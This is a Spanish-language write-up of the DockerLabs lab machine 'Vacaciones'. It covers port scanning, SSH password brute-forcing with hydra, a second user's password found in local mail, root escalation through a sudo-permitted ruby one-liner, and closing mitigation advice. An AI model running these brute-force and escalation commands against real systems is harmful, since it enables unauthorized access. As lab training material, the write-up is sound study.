# Writeup: Vacaciones (DockerLabs)

## Información General
* **Plataforma:** DockerLabs
* **Máquina:** Vacaciones
* **Dificultad:** Muy Fácil
* **Sistema Operativo:** Linux
* **Técnicas aplicadas:** Escaneo de puertos (`nmap`), fuerza bruta SSH (`hydra`), movimiento lateral mediante revisión de correo local (`/var/mail`) y escalada de privilegios vía `sudo` (`ruby` / GTFOBins).

---

## 1. Reconocimiento

Comenzamos realizando un escaneo de puertos sobre la IP objetivo (`172.17.0.2`):

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 172.17.0.2
```

El escaneo revela dos puertos abiertos:
* **22/tcp:** SSH
* **80/tcp:** HTTP

![Escaneo de puertos con Nmap](img/Escaneo_de_puertos.png)

---

## 2. Explotación (Acceso Inicial vía SSH)

Tras identificar el usuario `camilo` en la enumeración inicial, lanzamos un ataque de fuerza bruta por diccionario contra el servicio SSH utilizando `hydra` y `rockyou.txt`:

```bash
hydra -l camilo -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2
```

Obtenemos credenciales válidas para acceder al sistema:
* **Usuario:** `camilo`
* **Contraseña:** `password1`

![Fuerza bruta SSH con Hydra](img/Obtencion_de_credenciales_via_hydra.png)

Nos conectamos por SSH a la máquina víctima:

```bash
ssh camilo@172.17.0.2
```

---

## 3. Movimiento Lateral (Enumeración de Correo Local)

Una vez dentro como `camilo`, revisamos el directorio de correo del sistema en `/var/mail/camilo/` y leemos el archivo `correo.txt`:

```bash
cat /var/mail/camilo/correo.txt
```

En el mensaje encontramos la contraseña del usuario **`juan`** (`2k84dicb`):

![Contraseña encontrada en el correo local de Camilo](img/Contrasena_de_segundo_usuario.png)

Cambiamos de sesión hacia el usuario `juan` utilizando `su`:

```bash
su juan
```

---

## 4. Escalada de Privilegios

Como `juan`, enumeramos los permisos de `sudo` asignados al usuario:

```bash
sudo -l
```

Observamos que `juan` puede ejecutar `/usr/bin/ruby` como `root` sin necesidad de ingresar contraseña (`(ALL) NOPASSWD: /usr/bin/ruby`):

![Enumeración de permisos sudo de Juan](img/Posible_escalada_de_privilegios.png)

Aprovechamos este permiso (técnica documentada en *GTFOBins*) ejecutando una shell privilegiada mediante `ruby`, obteniendo acceso total como **root**:

```bash
sudo ruby -e 'exec "/bin/sh"'
whoami
```

![Acceso root mediante sudo ruby](img/Acceso_root.png)

---

## 5. Mitigación y Remediación

Para asegurar un servidor frente a estos vectores de ataque:
1. **Gestión segura de credenciales:** Evitar el envío o almacenamiento de contraseñas en texto plano a través de correos internos o archivos locales del sistema.
2. **Política de contraseñas y llaves SSH:** Prohibir contraseñas débiles (`password1`), deshabilitar el acceso SSH por contraseña (`PasswordAuthentication no`) y exigir llaves SSH (`PubkeyAuthentication yes`).
3. **Principio de mínimo privilegio en `sudoers`:** Evitar asignar permisos `NOPASSWD` sobre intérpretes de programación (`/usr/bin/ruby`, `python`, `perl`) capaces de invocar shells del sistema.
